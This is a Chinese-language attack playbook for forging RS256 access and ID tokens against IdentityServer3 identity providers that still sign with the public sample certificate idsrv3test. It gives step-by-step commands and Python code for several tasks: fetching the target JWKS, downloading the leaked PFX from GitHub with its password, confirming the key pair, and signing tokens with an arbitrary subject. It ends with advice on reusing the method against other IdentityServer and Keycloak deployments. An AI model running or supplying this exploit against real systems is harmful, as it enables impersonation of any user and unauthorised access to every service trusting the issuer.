# IdentityServer3 使用公开示例测试签名证书（idsrv3test）→ RS256 token 伪造

## 一句话
IdP 的 OIDC JWKS 公布的是 IdentityServer3 官方示例测试证书 idsrv3test 的公钥，
而它的私钥（idsrv3test.pfx，口令 `idsrv3test`）在 GitHub 多个公开仓库可匿名下载。
任何人可签发该 issuer 的合法 RS256 access/id token，冒充任意 sub。

## 前置条件
- 公网可达 IdP：`https://<IDP>/identity/.well-known/jwks`
- openssl 3.x（老 PFX 需 `-legacy`）、python3
- 可访问 GitHub raw（公开仓库）
- 本机挂代理/代理池时必须 `curl --noproxy '*'`（python: `requests.Session().trust_env=False`），
  否则代理页会造出假 200 —— 本类目标最常见误判

## 步骤 1：取目标公钥与证书身份
```bash
curl -sS --noproxy '*' https://<IDP>/identity/.well-known/jwks -o jwks.json
python3 -m json.tool jwks.json
# 关注 keys[].kid / x5t / x5c[0]

python3 - <<'EOF'
import json, base64
j = json.load(open('jwks.json'))
k = j['keys'][0]
print('kid =', k.get('kid'), 'x5t =', k.get('x5t'))
open('leaf.der','wb').write(base64.b64decode(k['x5c'][0]))
EOF

openssl x509 -inform der -in leaf.der -noout -subject -issuer -serial
# 典型默认测试证书回显：
#   subject=CN=idsrv3test
#   issuer=CN=DevRoot
#   serial=3506FE4F69DC22B340E9C2AF500D4659
```

## 步骤 2：获取公开私钥容器
```bash
# 按目标未换证书的惯例，先试官方示例路径（IdentityServer3 仓库 / eShopOnContainers 等）
curl -sSL --noproxy '*' -o idsrv3test.pfx \
  https://raw.githubusercontent.com/<owner>/<repo>/<path>/idsrv3test.pfx
md5sum idsrv3test.pfx     # 公开副本常见 3395 bytes / MD5 0eb306e0ea3f3380fc467cd501e3ce3b
```
可用 GitHub 代码搜索（文件名 `idsrv3test.pfx`）找更多副本，任一副本均可。

## 步骤 3：证明同一密钥对（核心判据，三条全中才成立）
```bash
# 3.1 模数比对：pfx 私钥 modulus 必须与 jwks 的 n 全等
openssl pkcs12 -in idsrv3test.pfx -passin pass:idsrv3test -nocerts -nodes -legacy \
  | openssl rsa -noout -modulus
# Modulus=AA74E4B0...C217

# 3.2 导处 pfx 内证书 DER，与目标 x5c 逐字节比对
openssl pkcs12 -in idsrv3test.pfx -passin pass:idsrv3test -nokeys -clcerts -legacy \
  | openssl x509 -outform der -out pfx.der
cmp pfx.der leaf.der          # 无输出 = 逐字节相同

# 3.3 x5t 一致性：base64url(sha1(leaf DER)) == jwks x5t
python3 -c "
import base64,hashlib
d=open('leaf.der','rb').read()
print(base64.urlsafe_b64encode(hashlib.sha1(d).digest()).rstrip(b'=').decode())
"
```

## 步骤 4：用公开私钥伪造 RS256 token
```bash
# 导出私钥
openssl pkcs12 -in idsrv3test.pfx -passin pass:idsrv3test -nocerts -nodes -legacy -out priv.pem

python3 - <<'EOF'
import base64, json, subprocess, time
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
hdr = {"alg":"RS256","typ":"JWT","kid":"<jwks kid>"}
pl  = {"iss":"https://<IDP>/identity",
       "sub":"<任意 user / 目标身份>",
       "aud":"<目标 API 的 audience>",
       "exp": int(time.time())+3600, "iat": int(time.time())}
si = b64(json.dumps(hdr,separators=(',',':')).encode())+"."+b64(json.dumps(pl,separators=(',',':')).encode())
open('si.txt','w').write(si)
EOF

openssl dgst -sha256 -sign priv.pem -out sig.bin si.txt
python3 -c "
import base64
sig=base64.urlsafe_b64encode(open('sig.bin','rb').read()).rstrip(b'=').decode()
print(open('si.txt').read()+'.'+sig)
" > forged.jwt
# 本地用目标 jwks 公钥验签应通过（256 字节 RS256 签名）
```

## 判据
- 成立：上面 3.1/3.2/3.3 全中 → 目标签名私钥已公开，**任何信任该 issuer 的
  客户端/资源服务器都会接受伪造 token**（可冒充任意 sub）。
- 注意：某个业务端点是否接受伪造 token 不是判据。本例 `/connect/userinfo` 对构造
  token 的响应只反映 aud 形态（aud 数组→500、aud 字符串→401），不区分密钥有效性；
  务必以"密钥同一性"坐实，别把端点 401 当成证否。

## 失败 / 常见原因
- jwks 有多把 key：逐把算 modulus 比对，别只看 kid 名。
- pfx 解不开：口令不一定是 `idsrv3test`；openssl 3 对 PBES1/RC2 需 `-legacy`
  或 `-provider legacy`。
- 目标已轮换证书：modulus / DER 比对不成立，此路即不适用。
- 有代理环境：`--noproxy '*'` / `trust_env=False`，否则 jwks 与 raw 都可能拿到代理页。

## 移值性
任何"未替换签名证书"的 IdentityServer3/IdentityServer4/示例 Keycloak 部署均可套用：
jwks → 证书 CN/serial 特征 → 公开仓库同名 pfx/p12 → modulus 比对 → 自签 token。